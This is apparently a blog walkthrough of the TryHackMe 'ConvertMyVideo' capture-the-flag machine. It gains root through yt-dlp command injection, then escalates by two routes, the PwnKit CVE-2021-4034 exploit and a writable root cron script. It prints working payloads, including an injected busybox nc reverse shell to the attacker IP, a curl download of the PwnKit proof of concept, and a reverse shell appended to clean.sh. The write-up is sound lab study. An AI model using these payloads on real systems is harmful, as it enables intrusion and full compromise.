+++
title = "ConvertMyVideo - Walkthrough"
date = "2026-11-15"
author = "nvru"
description = "Walkthrough for the ConvertMyVideo machine (Linux)."
tags = [
  "ctf",
  "walkthrough",
  "linux",
  "apache",
  "yt-dlp",
  "command-injection",
  "reverse-shell",
  "ssh",
  "pspy",
  "cron",
  "pkexec",
  "pwnkit",
  "privilege-escalation"
]
draft = false
+++

## Overview

- **Platform**: `TryHackMe`
- **Difficulty**: `Medium`
- **OS**: `Linux`
- **Attacker IP**: `192.168.147.6`
- **Target Machine IP**: `10.130.173.90`

The objective was to exploit a command injection vulnerability in the web application to gain initial access, then enumerate the system to identify privilege escalation paths and ultimately obtain root access.

---

## Port Scanning

### RustScan

I started with a full port scan using RustScan and Nmap's default scripts and version detection.

```bash
rustscan -a 10.130.173.90 -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 65:1b:fc:74:10:39:df:dd:d0:2d:f0:53:1c:eb:6d:ec (RSA)
|   256 c4:28:04:a5:c3:b9:6a:95:5a:4d:7a:6e:46:e2:14:db (ECDSA)
|_  256 ba:07:bb:cd:42:4a:f2:93:d1:05:d0:b3:4c:b1:d9:b1 (ED25519)
80/tcp open  http    syn-ack Apache httpd 2.4.29 ((Ubuntu))
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The target exposed two services:

- **22** - SSH (OpenSSH 7.6p1)
- **80** - HTTP (Apache 2.4.29)

The web application was the most interesting attack surface, so I started enumerating it.

---

## Enumeration

### HTTP Enumeration

Browsing to port **80** revealed a static-looking website.

![Website](/images/thm/convertmyvideo/http.png)

I inspected the page source, but nothing particularly interesting appeared.

![HTTP source](/images/thm/convertmyvideo/http_src.png)

The application contained a text box where users could submit a YouTube video ID. The application would then check the provided ID against YouTube.

This functionality caught my attention because the application appeared to process user-controlled input on the server.

### Testing the Video ID Functionality

I first changed the URL used by the application to point to my own machine to see whether the server would actually make an external request.

I used tcpdump to monitor incoming traffic on my VPN interface.

```bash
sudo tcpdump -i tun0 -v
```

The request successfully reached my machine.

![TCPDump](/images/thm/convertmyvideo/tcpdump.png)

Based on the errors returned by the application, I suspected that it was using **yt-dlp** to retrieve information about the submitted YouTube video.

Before investigating this further, I decided to enumerate the rest of the website.

### Nikto

I ran Nikto against the web server.

```bash
nikto -h http://10.130.173.90/
```

It didn't identify anything particularly useful.

### Directory Brute Forcing

Next, I used ffuf to discover hidden directories and files.

```bash
ffuf -u http://10.130.173.90/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -e php,html,js,bak,py,xml,txt -ac -c
```

The scan revealed an `/admin` directory.

![Admin directory](/images/thm/convertmyvideo/dir_brute.png)

Visiting it presented a password prompt.

![Admin password prompt](/images/thm/convertmyvideo/need_creds.png)

At this point, I had two possible directions:

- Investigate the authentication mechanism and attempt to find valid credentials.
- Continue investigating the suspected yt-dlp functionality.

I decided to focus on the second option because the error messages suggested that the application might be vulnerable to command injection.

---

## Initial Access

### yt-dlp Command Injection

After some testing, I managed to confirm command injection through the video ID functionality.

The following payload successfully executed a command:

```text
;id;
```

![Command injection](/images/thm/convertmyvideo/command_inject.png)

With command execution confirmed, I started exploring the application's directory.

Running `ls` inside the admin directory revealed the flag.

![Flag](/images/thm/convertmyvideo/fnd_flag.png)

### Getting a Reverse Shell

After confirming command execution, I tried different approaches to obtain an interactive shell.

BusyBox was available on the target and worked successfully.

I used the following payload to establish a reverse shell:

```bash
;busybox${IFS}nc${IFS}192.168.147.6${IFS}9001${IFS}-e${IFS}sh;
```

![Reverse shell](/images/thm/convertmyvideo/rev_shell.png)

With the reverse connection established, I had initial access to the machine.

---

## Privilege Escalation

### Enumerating the Admin Directory

With a working shell, I returned to the admin directory to investigate the password prompt discovered earlier.

This time, I found a `.htpasswd` file containing credentials used by the web application.

![Found credentials](/images/thm/convertmyvideo/fnd_creds.png)

I saved the hash locally and attempted to crack it using Hashcat.

### Cracking the Password

```bash
hashcat misc/hash /usr/share/seclists/Passwords/Leaked-Databases/rockyou-75.txt
```

The password was successfully recovered:

```text
REDACTED
```

![Cracked password](/images/thm/convertmyvideo/crack.png)

However, trying these credentials for the available users didn't work.

### User Enumeration

I checked the available users on the system.

```bash
cat /etc/passwd | grep sh$
```

The enumeration revealed another user named `dmv`.

![DMV user](/images/thm/convertmyvideo/dmv_user.png)

I also tried the recovered password against the other available accounts, including `root` and `www-data`, but none of these attempts worked.

![DMV authentication failed](/images/thm/convertmyvideo/no_dmv.png)

![Root authentication failed](/images/thm/convertmyvideo/no_root.png)

![www-data authentication failed](/images/thm/convertmyvideo/no_www_data.png)

The recovered password therefore didn't provide a direct route to another account.

---

### Method 1: PwnKit (CVE-2021-4034)

I continued looking for binaries with the SUID bit set.

```bash
find / -type f -perm -4000 -ls 2>/dev/null
```

Among the results, I found `pkexec`.

![SUID binaries](/images/thm/convertmyvideo/suid_fnd.png)

#### Identifying the pkexec Version

I checked the installed version of pkexec.

The system was running version **0.105**.

![pkexec version](/images/thm/convertmyvideo/pkexec_version.png)

This was interesting because older versions of PolicyKit's `pkexec` are affected by **CVE-2021-4034**, commonly known as PwnKit.

#### Exploiting PwnKit

After identifying the potentially vulnerable version, I decided to investigate PwnKit as a privilege escalation path.

I downloaded the public PoC from the following repository:

```bash
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit
```

I then transferred the binary to the target and executed it.

![PwnKit](/images/thm/convertmyvideo/exploit.png)

The exploit worked successfully, granting me **root access** to the machine.

```bash
whoami
```

```text
root
```

![Root shell](/images/thm/convertmyvideo/root.png)

---

### Method 2: Abusing a Root Cron Job

I also decided to investigate another possible privilege escalation path instead of relying only on PwnKit.

I downloaded and transferred **pspy** to the target. It is a tool that allows monitoring processes without requiring root privileges.

Repository: https://github.com/dominicbreuker/pspy

#### Monitoring Processes with pspy

I let pspy run for some time while monitoring the processes executed on the machine.

![pspy](/images/thm/convertmyvideo/pspy.png)

During the monitoring, I noticed that a script named `clean.sh` was being executed as **root** through a cron job.

This was particularly interesting, so I investigated the script and its permissions.

#### Exploiting clean.sh

I discovered that I could modify `clean.sh`. Since it was executed by root, I could use it to obtain a root shell.

I added the following reverse shell command to the script:

```bash
busybox nc 192.168.147.6 9004 -e /bin/bash
```

![clean.sh](/images/thm/convertmyvideo/clean_sh.png)

On my attacker machine, I started a listener on port **9004**:

```bash
nc -lnvp 9004
```

Once the cron job executed `clean.sh`, the reverse shell connected back to my machine.

![Root shell through cron](/images/thm/convertmyvideo/root_shell.png)

The connection provided a shell running as **root**.

```bash
whoami
```

```text
root
```

This confirmed a second successful privilege escalation path through the root-executed cron job.

---

## Conclusion

The initial foothold came from a command injection vulnerability in the application's YouTube video processing functionality.

After obtaining a reverse shell, I enumerated the system and discovered two independent privilege escalation paths:

1. **PwnKit (CVE-2021-4034):** Identified an outdated `pkexec` installation and successfully exploited it to obtain root access.
2. **Cron Job Abuse:** Used pspy to discover that `clean.sh` was executed as root, then modified the script to obtain another root reverse shell.

Both methods successfully provided root access to the target.
